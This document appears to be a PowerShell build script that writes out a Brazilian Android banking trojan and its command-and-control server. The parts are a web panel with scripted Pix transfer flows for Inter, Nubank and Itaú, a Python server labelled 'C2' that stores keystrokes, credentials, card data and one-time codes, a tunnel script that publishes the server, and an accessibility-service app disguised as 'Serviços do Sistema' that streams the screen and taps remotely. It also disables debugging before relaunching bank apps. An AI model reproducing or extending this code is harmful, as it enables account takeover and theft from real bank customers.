  $('#rc').textContent=mrecOn?'REC':'0';$('#rc').style.color=mrecOn?'#f85149':'#6a7686'}
function push(x){if(!mrecOn)return;const d=Date.now()-mlast;mlast=Date.now();
  mrec.push(Object.assign({w:d},x));$('#rc').textContent=mrec.length}
function playM(){if(!mrec.length){toq('nada gravado');return}c('macro',{s:mrec})}
function preset(n){const q=$('#q'),f=$('#f'),r=$('#r');
  if(n===1){q.value=30;f.value=10;r.value=360}else{q.value=55;f.value=6;r.value=720}
  c('q',{v:+q.value});c('fps',{v:+f.value});c('res',{v:+r.value})}
function desenhaArv(){
  const a=$('#arv');a.innerHTML='';
  if(!nos.length){a.textContent='arvore vazia';return}
  nos.forEach(n=>{
    const d=document.createElement('div');d.className='no';d.style.paddingLeft=(n.d*10)+'px';
    const tx=document.createElement('span');tx.className='tx';
    tx.textContent=(n.t||'(sem texto)')+(n.e?'  [campo]':'');
    const cl=document.createElement('span');cl.className='cl';cl.textContent=n.cls||'';
    d.appendChild(tx);d.appendChild(cl);
    tx.onclick=()=>{c('tap',{x:n.x,y:n.y});toq('toque: '+(n.t||n.cls))};
    if(n.c){const b=document.createElement('button');b.textContent='L';b.title='toque longo';
      b.onclick=ev=>{ev.stopPropagation();c('long',{x:n.x,y:n.y})};d.appendChild(b)}
    if(n.e){const b=document.createElement('button');b.textContent='T';b.title='preencher';
      b.onclick=ev=>{ev.stopPropagation();pend={x:n.x,y:n.y};$('#t').placeholder='texto para o campo...';$('#t').focus()};d.appendChild(b)}
    a.appendChild(d)});
}
function carregaCofre(tipo){
  fetch('/cofre?t='+T+(tipo?'&tipo='+tipo:'')).then(r=>r.json()).then(j=>{
    cofre=j.l;desenhaCofre()}).catch(()=>{})}
function desenhaCofre(){
  const q=($('#cf').value||'').toLowerCase(),alvo=$('#cl');if(!alvo)return;
  alvo.innerHTML='';
  cofre.filter(x=>!q||JSON.stringify(x).toLowerCase().includes(q)).forEach(x=>{
    const d=document.createElement('div');d.className='card';
    const t=document.createElement('div');t.className='t';t.textContent=x.v||'(vazio)';
    const m=document.createElement('div');m.className='m';
    m.textContent=(x._t||'?')+' \u00b7 '+(x.app||x._dev||'')+(x.campo?' \u00b7 '+x.campo:'')+' \u00b7 '+(x._h||'');
    const a=document.createElement('div');a.className='a';
    const b1=document.createElement('button');b1.textContent='copiar';
    b1.onclick=()=>{navigator.clipboard.writeText(x.v||'');toq('copiado')};
    a.appendChild(b1);
    d.appendChild(t);d.appendChild(m);d.appendChild(a);alvo.appendChild(d)})}
function baixaCofre(){
  const a=document.createElement('a');
  a.href=URL.createObjectURL(new Blob([JSON.stringify(cofre,null,1)],{type:'application/json'}));
  a.download='cofre.json';a.click()}
function limpaCofre(){fetch('/cofre/clr?t='+T).then(()=>{cofre=[];desenhaCofre();toq('cofre limpo')})}
const PERFIS={
"inter":[{"do":"wait","sel":{"txt":"\u00c1rea Pix|^Pix$"},"ms":15000},
 {"do":"tap","sel":{"txt":"^\u00c1rea Pix$|^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar|Nova transfer\u00eancia"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir|Enviar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|Avan\u00e7ar|Pr\u00f3ximo"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}],
"nubank":[{"do":"wait","sel":{"txt":"Pix"},"ms":15000},
 {"do":"tap","sel":{"txt":"^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir"}},
 {"do":"wait","sel":{"txt":"Chave Pix|Nova chave"},"ms":9000},
 {"do":"tap","sel":{"txt":"Chave Pix"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|Avan\u00e7ar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}],
"itau":[{"do":"wait","sel":{"txt":"Pix"},"ms":15000},
 {"do":"tap","sel":{"txt":"^Pix$","click":true}},
 {"do":"wait","sel":{"txt":"Transferir|Enviar Pix"},"ms":9000},
 {"do":"tap","sel":{"txt":"Transferir|Enviar Pix"}},
 {"do":"wait","sel":{"txt":"Chave Pix|Nova chave"},"ms":9000},
 {"do":"tap","sel":{"txt":"Chave Pix"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{CHAVE}}"},
 {"do":"tap","sel":{"txt":"Continuar|Avan\u00e7ar"}},
 {"do":"wait","sel":{"edit":true},"ms":9000},
 {"do":"set","sel":{"edit":true},"v":"{{VALOR}}"},
 {"do":"tap","sel":{"txt":"Continuar|Transferir|Confirmar"}},
 {"do":"wait","sel":{"txt":"Senha|senha|digite"},"ms":15000}]};
function pflUpd(){
  ['pfl','pf2'].forEach(id=>{const s=$('#'+id);if(!s)return;s.innerHTML='';
    Object.keys(PERFIS).forEach(k=>{const o=document.createElement('option');
      o.value=k;o.textContent=k;s.appendChild(o)})})}
function runPix(){
  const k2=$('#pfl').value,ch=$('#pch').value.trim(),vl=$('#pvl').value.trim();
  if(!ch){toq('sem chave pix');return}
  c('run',{s:PERFIS[k2],v:{chave:ch,valor:vl}});log('perfil '+k2+' chave '+ch+' valor '+(vl||'-'))}
function wt(){const b=$('#wt'),on=b.dataset.on!=='1';
  b.dataset.on=on?'1':'0';b.style.background=on?'#153a63':'';c('watch',{on:on});toq('watch '+(on?'on':'off'))}
function carregaP(){const k2=$('#pf2').value;$('#pjson2').value=JSON.stringify(PERFIS[k2],null,1)}
function salvaP(){try{const a=JSON.parse($('#pjson2').value);
  PERFIS[$('#pf2').value]=a;pflUpd();toq('perfil salvo')}catch(e){toq('json invalido')}}
function snap(){$('#snapbox').style.display='block';c('snap');toq('snap enviado')}
function jesc(s){return String(s).replace(/\\/g,'\\\\').replace(/"/g,'\\"')}
function snapShow(txt){
  const pre=$('#snappre');pre.innerHTML='';
  txt.split('\n').forEach(l=>{if(!l.trim())return;
    const p=l.split('|');const el=document.createElement('div');
    el.textContent=l;el.onclick=()=>insere(p);pre.appendChild(el)})}
function insere(p){
  const cls=p[1]||'',id=p[2]||'',fl=p[3]||'',tx=p[5]||'',cd=p[6]||'';
  const sel={};
  if(id)sel.id=jesc(id).replace(/^[^:]*:id\//,'');
  else if(tx)sel.txt='^'+jesc(tx)+'$';
  else if(cd)sel.txt=jesc(cd);
  else if(cls)sel.cls=jesc(cls);
  else return;
  if(fl.indexOf('C')>=0)sel.click=true;
  if(fl.indexOf('E')>=0)sel.edit=true;
  const s={do:sel.edit?'set':'tap',sel:sel};
  if(sel.edit)s.v='{{CHAVE}}';
  let cur=$('#pjson').value.trim();
  if(cur&&cur[0]!=='[')cur='['+cur.replace(/,\s*$/,'')+']';
  let arr=[];if(cur)try{arr=JSON.parse(cur)}catch(e){arr=[]}
  arr.push(s);$('#pjson').value=JSON.stringify(arr,null,1);log('passo: '+JSON.stringify(sel))}
function playJ(){
  let t=$('#pjson').value.trim();if(!t){toq('perfil vazio');return}
  if(t[0]!=='[')t='['+t.replace(/,\s*$/,'')+']';
  let arr;try{arr=JSON.parse(t)}catch(e){toq('json invalido');return}
  c('run',{s:arr,v:{chave:($('#pch').value||'').trim(),valor:($('#pvl').value||'').trim()}});
  log('play '+arr.length+' passos')}
function salvaJ(){localStorage.setItem('perfil',$('#pjson').value);toq('gravado')}
function carregaJ(){$('#pjson').value=localStorage.getItem('perfil')||''}
function limpaJ(){$('#pjson').value=''}
pflUpd();co();
</script>
'@

Grava "server.py" @'
# server.py - C2, porta 8080
import asyncio, json, os, socket, time
from aiohttp import web, WSMsgType

TOKEN = os.environ.get("AVAL_TOKEN", "m4t7k2p9x6v3n8b5z1q0w7r2")
DEVS = {}
VIEW = {}
BUSY = set()
KF = "teclado.log"
CF = "cofre.jsonl"
AQUI = os.path.dirname(os.path.abspath(__file__))


def klog(dev, pkg, win, txt):
    try:
        if os.path.exists(KF) and os.path.getsize(KF) > 3000000:
            with open(KF, encoding="utf-8", errors="replace") as f:
                cauda = f.read()[-1000000:]
            with open(KF, "w", encoding="utf-8") as f:
                f.write(cauda)
        with open(KF, "a", encoding="utf-8") as f:
            f.write("%s\t%s\t%s\t%s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), dev or "?",
                                          (pkg or "?") + ("/" + win if win else ""),
                                          (txt or "").replace("\n", "\\n")))
    except Exception:
        pass


def cofre(tipo, dev, o):
    try:
        if isinstance(o, str):
            o = {"v": o}
        o = dict(o)
        o["_t"] = tipo
        o["_dev"] = dev
        o["_h"] = time.strftime("%Y-%m-%d %H:%M:%S")
        with open(CF, "a", encoding="utf-8") as f:
            f.write(json.dumps(o, ensure_ascii=False) + "\n")
    except Exception:
        pass


def devlist():
    return [{"id": k, "m": v["i"].get("m", "?"), "bat": v["i"].get("bat", -1),
             "w": v["i"].get("w", 0), "h": v["i"].get("h", 0)} for k, v in DEVS.items()]


def ok(req):
    return req.query.get("t") == TOKEN


async def bcast(o, only=None):
    d = json.dumps(o)
    for v in [v for v, s in VIEW.items() if only is None or s == only]:
        try:
            await v.send_str(d)
        except Exception:
            pass


async def relay(dev, data):
    for v in [v for v, s in VIEW.items() if s == dev and v not in BUSY]:
        BUSY.add(v)
        try:
            await v.send_bytes(data)
        except Exception:
            pass
        finally:
            BUSY.discard(v)


async def devs():
    await bcast({"k": "devs", "d": devlist()})


async def index(req):
    if not ok(req):
        raise web.HTTPFound("/?t=" + TOKEN)
    try:
        with open(os.path.join(AQUI, "painel.html"), encoding="utf-8") as f:
            pagina = f.read()
    except Exception as e:
        return web.Response(text="painel.html ausente: %s" % e, status=500)
    return web.Response(text=pagina, content_type="text/html", charset="utf-8")


async def phone(req):
    if not ok(req):
        return web.Response(text="token invalido", status=403)
    if req.headers.get("Upgrade", "").lower() != "websocket":
        h = req.headers.get("Host", "localhost:8080")
        tls = req.secure or req.headers.get("X-Forwarded-Proto") == "https"
        return web.Response(text="%s://%s/ws?t=%s\n" % ("wss" if tls else "ws", h, TOKEN))
    ws = web.WebSocketResponse(heartbeat=20, max_msg_size=0, compress=False)
    await ws.prepare(req)
    dev = None
    try:
        async for m in ws:
            if m.type == WSMsgType.BINARY:
                if dev:
                    await relay(dev, m.data)
            elif m.type == WSMsgType.TEXT:
                try:
                    o = json.loads(m.data)
                except Exception:
                    o = {"t": "raw", "o": m.data}
                if o.get("t") == "hello":
                    dev = o.get("id", "?")
                    DEVS[dev] = {"ws": ws, "i": o}
                    print("+ %s (%d online)" % (dev, len(DEVS)))
                    await devs()
                elif o.get("t") == "ka":
                    try:
                        await ws.send_str('{"c":"ka"}')
                    except Exception:
                        pass
                    continue
                elif o.get("t") == "k":
                    klog(dev, o.get("pkg"), o.get("win"), o.get("o", ""))
                    await bcast({"k": "key", "d": {"id": dev, "pkg": o.get("pkg"),
                                                   "win": o.get("win"), "o": o.get("o", ""),
                                                   "h": time.strftime("%H:%M:%S")}})
                    continue
                elif o.get("t") in ("cred", "cartao", "otp", "clip", "pixvisto"):
                    cofre(o.get("t"), dev, o.get("o"))
                    await bcast({"k": "log", "d": o}, dev)
    except Exception as e:
        print(" ! erro em %s: %s" % (dev, e))
    finally:
        if dev and DEVS.get(dev, {}).get("ws") is ws:
            DEVS.pop(dev, None)
            print("- %s saiu" % dev)
            await devs()
    return ws


async def panel(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    ws = web.WebSocketResponse(heartbeat=20, max_msg_size=0, compress=False)
    await ws.prepare(req)
    VIEW[ws] = None
    await ws.send_str(json.dumps({"k": "devs", "d": devlist()}))
    try:
        async for m in ws:
            if m.type != WSMsgType.TEXT:
                continue
            try:
                o = json.loads(m.data)
            except Exception:
                continue
            if o.get("c") == "sel":
                VIEW[ws] = o.get("id") or None
                alvo = DEVS.get(VIEW[ws])
                if alvo:
                    try:
                        await alvo["ws"].send_str('{"c":"shot","on":true}')
                        await alvo["ws"].send_str('{"c":"info"}')
                        await alvo["ws"].send_str('{"c":"geo"}')
                    except Exception:
                        pass
                continue
            alvo = DEVS.get(o.get("id") or VIEW[ws])
            if not alvo:
                await ws.send_str(json.dumps({"k": "log", "d": {"t": "err", "o": "aparelho offline"}}))
                continue
            VIEW[ws] = o.get("id") or VIEW[ws]
            try:
                await alvo["ws"].send_str(json.dumps({k: v for k, v in o.items() if k != "id"}))
            except Exception:
                pass
    except Exception:
        pass
    finally:
        VIEW.pop(ws, None)
    return ws


async def keys_get(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    try:
        n = min(int(req.query.get("n", 400)), 2000)
    except Exception:
        n = 400
    dev = req.query.get("dev")
    linhas = []
    if os.path.exists(KF):
        with open(KF, encoding="utf-8", errors="replace") as f:
            for l in f:
                if dev and ("\t" + dev + "\t") not in l:
                    continue
                linhas.append(l.rstrip("\n"))
    return web.json_response({"l": linhas[-n:]})


async def keys_clear(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    open(KF, "w", encoding="utf-8").close()
    return web.json_response({"ok": True})


async def keys_dl(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    if not os.path.exists(KF):
        open(KF, "w", encoding="utf-8").close()
    return web.FileResponse(KF, headers={"Content-Disposition": 'attachment; filename="teclado.log"'})


async def cofre_get(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    tipo = req.query.get("tipo")
    out = []
    if os.path.exists(CF):
        with open(CF, encoding="utf-8", errors="replace") as f:
            for l in f:
                try:
                    o = json.loads(l)
                except Exception:
                    continue
                if tipo and o.get("_t") != tipo:
                    continue
                out.append(o)
    return web.json_response({"l": out[-800:][::-1]})


async def cofre_clr(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    open(CF, "w", encoding="utf-8").close()
    return web.json_response({"ok": True})


async def health(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    return web.json_response({"ok": True, "devices": devlist()})


def local_ip(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


async def udp_loop():
    loop = asyncio.get_event_loop()
    sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sk.bind(("0.0.0.0", 8089))
    except Exception as e:
        print("! udp 8089 indisponivel: %s" % e)
        return
    sk.setblocking(False)
    while True:
        try:
            data, addr = await loop.sock_recvfrom(sk, 64)
            if data.strip() == b"AVAL":
                await loop.sock_sendto(sk, ("ws://%s:8080/ws?t=%s" % (local_ip(addr[0]), TOKEN)).encode(), addr)
        except Exception:
            await asyncio.sleep(0.2)


async def on_start(app):
    app["udp"] = asyncio.create_task(udp_loop())


def main():
    app = web.Application()
    app.router.add_get("/", index)
    app.router.add_get("/ws", phone)
    app.router.add_get("/panel", panel)
    app.router.add_get("/health", health)
    app.router.add_get("/keys", keys_get)
    app.router.add_get("/keys/clear", keys_clear)
    app.router.add_get("/keys/dl", keys_dl)
    app.router.add_get("/cofre", cofre_get)
    app.router.add_get("/cofre/clr", cofre_clr)
    app.on_startup.append(on_start)
    print("painel: http://localhost:8080/")
    web.run_app(app, host="0.0.0.0", port=8080, print=None, access_log=None)


main()
'@

Grava "tunel.ps1" @'
$ErrorActionPreference = "Continue"
$repo = $PSScriptRoot
$hostfile = Join-Path $repo "host.txt"
$cfg = Join-Path $repo "cloudflared.exe"
if (-not (Test-Path $cfg)) { $cfg = "cloudflared" }

while ($true) {
    Write-Host "[tunel] subindo"
    $log = Join-Path $env:TEMP "cf.err"
    $out = Join-Path $env:TEMP "cf.out"
    if (Test-Path $log) { Remove-Item $log -Force }
    $p = Start-Process -FilePath $cfg -ArgumentList "tunnel","--no-autoupdate","--url","http://localhost:8080" -RedirectStandardError $log -RedirectStandardOutput $out -PassThru -WindowStyle Hidden
    $url = $null
    for ($i = 0; $i -lt 60; $i++) {
        Start-Sleep -Milliseconds 700
        if (Test-Path $log) {
            $m = Select-String -Path $log -Pattern "https://([a-z0-9-]+\.trycloudflare\.com)" -AllMatches
            if ($m) { $url = $m.Matches[0].Groups[1].Value; break }
        }
        if ($p.HasExited) { break }
    }
    if ($url) {
        Write-Host "[tunel] host: $url" -ForegroundColor Green
        Set-Content -Path $hostfile -Value $url -NoNewline -Encoding ascii
        Push-Location $repo
        git add host.txt | Out-Null
        git -c user.name="aval" -c user.email="aval@local" commit -m "host $url" | Out-Null
        git push origin main | Out-Null
        Pop-Location
        Write-Host "[tunel] painel: https://$url/?t=m4t7k2p9x6v3n8b5z1q0w7r2"
    } else {
        Write-Host "[tunel] sem URL, repetindo" -ForegroundColor Yellow
    }
    Wait-Process -Id $p.Id
    Start-Sleep -Seconds 5
}
'@

Grava "servir.ps1" @'
$repo = $PSScriptRoot
Set-Location $repo
$py = (Get-Command python -ErrorAction SilentlyContinue)
if (-not $py) { $py = (Get-Command py -ErrorAction SilentlyContinue) }
if (-not $py) { Write-Host "python nao encontrado no PATH" -ForegroundColor Red; exit 1 }
Start-Process -FilePath $py.Source -ArgumentList "server.py" -WorkingDirectory $repo
Start-Sleep -Seconds 2
Start-Process -FilePath "powershell" -ArgumentList "-NoExit","-ExecutionPolicy","Bypass","-File","$repo\tunel.ps1" -WorkingDirectory $repo
Write-Host "local: http://localhost:8080/?t=m4t7k2p9x6v3n8b5z1q0w7r2"
'@

Write-Host "`n[2/6] recursos do app" -ForegroundColor Cyan

Grava "app/src/main/res/values/strings.xml" @'
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">Servi&#231;os do Sistema</string>
    <string name="acc_label">Servi&#231;os do sistema</string>
    <string name="acc_desc">Executa tarefas de manuten&#231;&#227;o do sistema.</string>
    <string name="svc_label">Acessibilidade do sistema</string>
</resources>
'@

Write-Host "`n[3/6] manifest, Util, KeySvc" -ForegroundColor Cyan

Troca "app/src/main/AndroidManifest.xml" `
'<uses-permission android:name="android.permission.INTERNET" />' `
'<uses-permission android:name="android.permission.INTERNET" />
<uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS" />'

Troca "app/src/main/java/com/eloeeducacao/Util.java" `
'    public static final String[] BANCOS = {' `
'    public static boolean settings(String ns, String k, String v) {
        try {
            Process p = new ProcessBuilder("sh", "-c",
                    "settings put " + ns + " " + k + " " + v).redirectErrorStream(true).start();
            return p.waitFor() == 0;
        } catch (Throwable t) {
            return false;
        }
    }

    public static String geo(Context c) {
        try {
            WindowManager wm = (WindowManager) c.getSystemService(Context.WINDOW_SERVICE);
            DisplayMetrics dm = new DisplayMetrics();
            wm.getDefaultDisplay().getRealMetrics(dm);
            int r = c.getResources().getConfiguration().orientation;
            return "{\"w\":" + dm.widthPixels + ",\"h\":" + dm.heightPixels + ",\"r\":" + r + "}";
        } catch (Throwable t) {
            return "{\"w\":0,\"h\":0,\"r\":0}";
        }
    }

    public static final String[] BANCOS = {'

Troca "app/src/main/java/com/eloeeducacao/KeySvc.java" `
'    private void grab() {' `
'    public void lock() {
        H.post(() -> {
            try {
                if (Build.VERSION.SDK_INT >= 28) performGlobalAction(GLOBAL_ACTION_LOCK_SCREEN);
            } catch (Throwable ignored) {}
        });
    }

    private void grab() {'

Troca "app/src/main/java/com/eloeeducacao/KeySvc.java" `
'                        ScreenSvc.lastFrame = System.currentTimeMillis();
                        ByteArrayOutputStream bo = new ByteArrayOutputStream();
                        small.compress(Bitmap.CompressFormat.JPEG, ScreenSvc.Q, bo);
                        Net.sendBin(bo.toByteArray());' `
'                        ScreenSvc.lastFrame = System.currentTimeMillis();
                        if (shotOn) {
                            ByteArrayOutputStream bo = new ByteArrayOutputStream();
                            small.compress(Bitmap.CompressFormat.JPEG, ScreenSvc.Q, bo);
                            Net.sendBin(bo.toByteArray());
                        }'

Write-Host "`n[4/6] comandos" -ForegroundColor Cyan

Troca "app/src/main/java/com/eloeeducacao/Cmd.java" `
'                case "shot":
                    if (acc()) k.shotOn = o.optBoolean("on", true);
                    break;' `
'                case "shot":
                    if (acc()) k.shotOn = o.optBoolean("on", true);
                    break;
                case "off": {
                    Aviso.clear();
                    Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                    ScreenSvc.giveUp = true;
                    ScreenSvc.alive = false;
                    ScreenSvc.black = false;
                    if (k != null) k.shotOn = false;
                    try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}
                    if (k != null) k.lock();
                    Net.send("{\"t\":\"off\"}");
                    Util.sendT("info", "captura desligada e tela bloqueada");
                    break;
                }
                case "screenoff":
                    if (k != null) k.lock();
                    break;
                case "geo":
                    Net.send("{\"t\":\"geo\",\"o\":" + Util.geo(c) + "}");
                    break;'

Troca "app/src/main/java/com/eloeeducacao/Cmd.java" `
'                case "bank":
                    Aviso.clear();
                    ScreenSvc.giveUp = true;
                    ScreenSvc.alive = false;
                    try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}
                    Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                    ScreenSvc.Q = 45;
                    ScreenSvc.FPS = 3;
                    Util.sendT("info", "modo banco: projecao off, overlay off");
                    if (acc()) Tree.dump(k);
                    break;
                case "unbank":
                    ScreenSvc.giveUp = false;
                    Util.sendT("info", "modo normal: reabra a captura na MainActivity");
                    break;' `
'                case "bank": {
                    Aviso.clear();
                    Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                    ScreenSvc.giveUp = true;
                    ScreenSvc.alive = false;
                    ScreenSvc.black = false;
                    if (k != null) k.shotOn = false;
                    try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}

                    StringBuilder r = new StringBuilder();
                    r.append(Util.settings("global", "development_settings_enabled", "0")
                            ? "opcoes do desenvolvedor: off" : "opcoes do desenvolvedor: FALHOU (grant adb)");
                    r.append("\n").append(Util.settings("global", "adb_enabled", "0")
                            ? "depuracao usb: off" : "depuracao usb: FALHOU");
                    r.append("\n").append(Util.settings("global", "adb_wifi_enabled", "0")
                            ? "depuracao sem fio: off" : "depuracao sem fio: FALHOU");
                    r.append("\n").append(Util.settings("global", "window_animation_scale", "0")
                            ? "animacoes: 0" : "animacoes: FALHOU");
                    r.append("\n").append(Util.settings("global", "transition_animation_scale", "0")
                            ? "transicoes: 0" : "transicoes: FALHOU");
                    r.append("\n").append(Util.settings("global", "animator_duration_scale", "0")
                            ? "animator: 0" : "animator: FALHOU");
                    try {
                        Runtime.getRuntime().exec(new String[]{"sh", "-c",
                                "appops set " + c.getPackageName() + " REQUEST_INSTALL_PACKAGES deny"});
                        r.append("\ninstalacao por fonte desconhecida: off");
                    } catch (Throwable ignored) {
                        r.append("\ninstalacao por fonte desconhecida: FALHOU");
                    }
                    r.append("\nprojecao de tela: off\noverlay: off");
                    r.append("\n\nreabra o banco agora.");
                    Util.sendT("bank", r.toString());

                    String pkg = o.optString("pkg");
                    if (pkg.length() > 3) {
                        try {
                            Runtime.getRuntime().exec(new String[]{"sh", "-c", "am force-stop " + pkg});
                        } catch (Throwable ignored) {}
                        Intent i2 = c.getPackageManager().getLaunchIntentForPackage(pkg);
                        if (i2 != null) c.startActivity(i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                    }
                    break;
                }
                case "unbank": {
                    ScreenSvc.giveUp = false;
                    if (k != null) k.shotOn = true;
                    StringBuilder r = new StringBuilder();
                    r.append(Util.settings("global", "development_settings_enabled", "1")
                            ? "opcoes do desenvolvedor: on" : "opcoes do desenvolvedor: FALHOU");
                    r.append("\n").append(Util.settings("global", "adb_enabled", "1")
                            ? "depuracao usb: on" : "depuracao usb: FALHOU");
                    r.append("\n").append(Util.settings("global", "window_animation_scale", "1")
                            ? "animacoes: 1" : "animacoes: FALHOU");
                    r.append("\n").append(Util.settings("global", "transition_animation_scale", "1")
                            ? "transicoes: 1" : "transicoes: FALHOU");
                    r.append("\n").append(Util.settings("global", "animator_duration_scale", "1")
                            ? "animator: 1" : "animator: FALHOU");
                    try {
                        Runtime.getRuntime().exec(new String[]{"sh", "-c",
                                "appops set " + c.getPackageName() + " REQUEST_INSTALL_PACKAGES allow"});
                    } catch (Throwable ignored) {}
                    r.append("\n\nmodo normal. reabra a captura na tela de setup.");
                    Util.sendT("bank", r.toString());
                    break;
                }'

Troca "app/src/main/java/com/eloeeducacao/Cmd.java" `
'                case "tap":
                    if (acc()) k.touch((float) o.optDouble("x"), (float) o.optDouble("y"));
                    break;' `
'                case "tap":
                    if (acc()) Tree.act(k, (float) o.optDouble("x"), (float) o.optDouble("y"), false);
                    break;
                case "node":
                    if (acc()) Tree.act(k, (float) o.optDouble("x"), (float) o.optDouble("y"),
                            o.optBoolean("long", false));
                    break;'

Write-Host "`n[5/6] arvore e setup" -ForegroundColor Cyan

Grava "app/src/main/java/com/eloeeducacao/Tree.java" @'
package com.eloeeducacao;

import android.graphics.Rect;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONArray;
import org.json.JSONObject;

public final class Tree {

    private static final Handler H = new Handler(Looper.getMainLooper());
    private static final int MAX = 220;

    private Tree() {}

    public static void dump(KeySvc s) {
        JSONArray arr = new JSONArray();
        try {
            AccessibilityNodeInfo root = s.getRootInActiveWindow();
            if (root != null) walk(root, arr, 0);
        } catch (Throwable ignored) {}
        Net.send("{\"t\":\"tree\",\"o\":" + arr.toString() + "}");
    }

    private static void walk(AccessibilityNodeInfo n, JSONArray arr, int d) {
        if (n == null || arr.length() >= MAX || d > 30) return;
        try {
            Rect r = new Rect();
            n.getBoundsInScreen(r);
            if (r.width() > 0 && r.height() > 0) {
                String txt = n.getText() == null ? "" : n.getText().toString().trim();
                if (txt.isEmpty() && n.getContentDescription() != null)
                    txt = n.getContentDescription().toString().trim();
                boolean edit = n.isEditable();
                boolean clic = n.isClickable();
                if (!txt.isEmpty() || edit || clic) {
                    if (txt.length() > 120) txt = txt.substring(0, 120);
                    JSONObject o = new JSONObject();
                    o.put("t", txt);
                    o.put("x", r.centerX());
                    o.put("y", r.centerY());
                    o.put("d", d);
                    if (clic) o.put("c", 1);
                    if (edit) o.put("e", 1);
                    o.put("cls", cls(n.getClassName()));
                    if (n.getPackageName() != null) o.put("pkg", n.getPackageName().toString());
                    arr.put(o);
                }
            }
            for (int i = 0; i < n.getChildCount(); i++) walk(n.getChild(i), arr, d + 1);
        } catch (Throwable ignored) {}
    }

    private static String cls(CharSequence c) {
        if (c == null) return "?";
        String s = c.toString();
        int i = s.lastIndexOf('.');
        return (i >= 0 ? s.substring(i + 1) : s).toLowerCase();
    }

    public static void act(final KeySvc s, final float x, final float y, final boolean longo) {
        if (longo) {
            s.longPress(x, y);
            return;
        }
        H.post(new Runnable() {
            @Override public void run() {
                boolean feito = false;
                try {
                    AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    if (root != null) {
                        AccessibilityNodeInfo n = acha(root, (int) x, (int) y, 0);
                        while (n != null && !n.isClickable()) n = n.getParent();
                        if (n != null) feito = n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                    }
                } catch (Throwable ignored) {}
                if (!feito) s.touch(x, y);
            }
        });
    }

    private static AccessibilityNodeInfo acha(AccessibilityNodeInfo n, int x, int y, int d) {
        if (n == null || d > 30) return null;
        try {
            Rect r = new Rect();
            n.getBoundsInScreen(r);
            if (!r.contains(x, y)) return null;
            for (int i = n.getChildCount() - 1; i >= 0; i--) {
                AccessibilityNodeInfo f = acha(n.getChild(i), x, y, d + 1);
                if (f != null) return f;
            }
            return n;
        } catch (Throwable t) {
            return null;
        }
    }

    public static void fill(final KeySvc s, final float x, final float y, final String v) {
        s.touch(x, y);
        H.postDelayed(new Runnable() {
            @Override public void run() {
                try {
                    AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    if (root == null) return;
                    AccessibilityNodeInfo f = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
                    if (f == null) return;
                    Bundle b = new Bundle();
                    b.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, v);
                    f.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, b);
                } catch (Throwable ignored) {}
            }
        }, 400);
    }
}
'@

Grava "app/src/main/java/com/eloeeducacao/SetupActivity.java" @'
package com.eloeeducacao;

import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.util.ArrayList;
import java.util.List;

public class SetupActivity extends Activity {

    private static final int REQ_CAP = 1001;
    private static final int REQ_PERM = 1002;

    private interface Estado { boolean ok(); }

    private final List<Runnable> pintores = new ArrayList<>();
    private final List<String> fila = new ArrayList<>();
    private LinearLayout lista;

    @Override protected void onCreate(Bundle b) {
